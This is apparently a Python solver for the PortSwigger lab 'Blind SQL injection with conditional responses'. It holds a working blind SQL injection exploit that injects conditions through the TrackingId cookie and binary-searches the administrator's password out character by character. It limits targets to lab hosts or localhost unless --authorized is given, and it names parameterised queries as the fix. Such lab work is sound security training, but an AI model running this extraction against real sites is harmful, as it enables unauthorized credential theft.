"""Solves the PortSwigger lab "Blind SQL injection with conditional responses".

    python burtforce.py

The page says "Welcome back!" when the TrackingId cookie is known. The lab puts that cookie
into an SQL query without protection, so the text appears or disappears depending on any
condition we add. Asking "is the character bigger than N?" seven times gives one character.

Settings in the .env file (never commit that file):

    BURT_URL           the address of your lab
    BURT_SESSION       value of its "session" cookie
    BURT_TRACKING_ID   value of its "TrackingId" cookie

How to prevent the hole: use parameterised queries, also for values that come from cookies.
"""

# This script shows what the hole can do. The scanner of this project (mini_scanner.py)
# only proves that a hole exists and never reads data out of a database. Therefore this file
# runs against training labs and your own computer; any other host needs --authorized.
#
#   Oracle.ask(condition)   one request: is this SQL condition true?
#   Oracle.number(...)      a whole number, found by halving the range again and again
#   main()                  checks that the lab reacts, then length, then each character
import argparse
import os
from http.cookiejar import DefaultCookiePolicy
from urllib.parse import urlsplit

import requests
from dotenv import load_dotenv

SIGNAL = "Welcome back!"                # shown when the query found a row
LAB_DOMAIN = ".web-security-academy.net"
PASSWORD = "(SELECT password FROM users WHERE username='administrator')"


class LabError(Exception):
    """The lab does not behave as expected (expired, wrong cookie, no connection)."""


class Oracle:
    """Answers yes/no questions about the database, one request for each question."""

    def __init__(self, url, session_cookie, tracking_id):
        self.url = url
        self.session_cookie = session_cookie
        self.tracking_id = tracking_id
        self.http = requests.Session()  # keeps the connection open: much faster
        # Our two cookies are given with every request; the answers must not add others.
        self.http.cookies.set_policy(DefaultCookiePolicy(allowed_domains=[]))
        self.requests = 0

    def ask(self, condition):
        """True when the SQL condition is true.

        The condition must not contain ";" (it would end the cookie), and quotes only in
        pairs. That is why characters are compared by their number."""
        cookies = {"TrackingId": f"{self.tracking_id}' AND {condition}--",
                   "session": self.session_cookie}
        self.requests += 1
        try:
            r = self.http.get(self.url, cookies=cookies, timeout=10)
        except requests.RequestException as exc:
            raise LabError(f"no answer from the lab: {exc}") from exc
        if r.status_code != 200:
            raise LabError(f"HTTP {r.status_code} - the lab has probably expired: start it again "
                           f"and update BURT_URL, BURT_SESSION and BURT_TRACKING_ID")
        return SIGNAL in r.text

    def number(self, expression, low, high):
        """The value of an SQL expression that lies between low and high (both included),
        or None when it does not."""
        if not self.ask(f"{expression} BETWEEN {low} AND {high}"):
            return None
        while low < high:
            middle = (low + high) // 2
            if self.ask(f"{expression}>{middle}"):
                low = middle + 1
            else:
                high = middle
        return low


def is_training_host(url):
    """A lab of the Web Security Academy, or this computer."""
    host = (urlsplit(url).hostname or "").lower()
    return host.endswith(LAB_DOMAIN) or host in ("localhost", "127.0.0.1", "::1")


def read_password(oracle, printer=print):
    """The administrator's password, one character after the other."""
    # -- without this check an expired lab would look like "no password found"
    if not oracle.ask("'1'='1'") or oracle.ask("'1'='2'"):
        raise LabError(f"the page does not react: {SIGNAL!r} must appear for a true condition "
                       f"only. Check BURT_TRACKING_ID and BURT_SESSION")
    length = oracle.number(f"LENGTH({PASSWORD})", 1, 100)
    if length is None:
        raise LabError("there is no user 'administrator' with a password of 1-100 characters")
    printer(f"Password length: {length}")
    found = ""
    for position in range(1, length + 1):
        code = oracle.number(f"ASCII(SUBSTRING({PASSWORD},{position},1))", 32, 126)
        if code is None:
            raise LabError(f"character {position} is not a printable ASCII character "
                           f"(found so far: {found})")
        found += chr(code)
        printer(f"Position {position}: {found}")
    return found


def main():
    """Read the settings, check the host, solve the lab. Returns the exit code."""
    ap = argparse.ArgumentParser(description='Solve the PortSwigger lab "Blind SQL injection with '
                                             'conditional responses". Settings: .env file.')
    ap.add_argument("--authorized", action="store_true",
                    help=f"needed for hosts outside {LAB_DOMAIN} and localhost: confirm that you "
                         f"are allowed to read data from them")
    args = ap.parse_args()

    load_dotenv()
    names = ("BURT_URL", "BURT_SESSION", "BURT_TRACKING_ID")
    url, session_cookie, tracking_id = ((os.getenv(n) or "").strip() for n in names)
    if not (url and session_cookie and tracking_id):
        ap.error(f"set {', '.join(names)} in your .env file")
    if not is_training_host(url) and not args.authorized:
        ap.error(f"BURT_URL is not a lab ({LAB_DOMAIN}) and not this computer: add --authorized "
                 f"if you have permission to read data from it")

    oracle = Oracle(url, session_cookie, tracking_id)
    try:
        password = read_password(oracle)
    except LabError as exc:
        print(f"Stopped: {exc}")
        return 1
    except KeyboardInterrupt:
        print("Stopped.")
        return 130
    print(f"Password of 'administrator': {password}   ({oracle.requests} requests)")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
